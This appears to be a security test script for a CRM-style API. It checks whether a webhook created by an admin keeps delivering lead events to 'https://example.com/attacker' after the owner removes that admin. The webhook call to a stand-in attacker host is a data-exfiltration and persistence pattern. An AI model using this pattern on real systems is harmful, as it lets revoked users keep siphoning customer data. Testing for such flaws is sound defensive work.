import { reg, api, join } from './lib.mjs'
const o = await reg('t19')
const a = await join(o, 'admin', 'adm')
const w = await api('POST', '/integrations/webhooks', {
  token: a.token,
  body: { url: 'https://example.com/attacker', events: ['lead.created', 'deal.won'].slice(0, 1) },
})
console.log('admin creates webhook', w.s)
console.log('owner removes admin', (await api('DELETE', '/org/members/' + a.user.id, { token: o.token })).s)
const l = await api('GET', '/integrations/webhooks', { token: o.token })
console.log(
  'webhooks after removal:',
  l.j.data.length,
  'active:',
  l.j.data[0]?.active,
  'fields:',
  Object.keys(l.j.data[0] || {}).join(','),
)
const lead = await api('POST', '/leads', { token: o.token, body: { name: 'event trigger' } })
await new Promise((r) => setTimeout(r, 12000))
const d = await api('GET', '/integrations/webhooks/' + w.j.data._id + '/deliveries', { token: o.token })
console.log(
  "deliveries queued for the removed admin's endpoint:",
  d.j?.data?.length ?? JSON.stringify(d.j).slice(0, 120),
  JSON.stringify(d.j?.data?.[0] || {}).slice(0, 200),
)
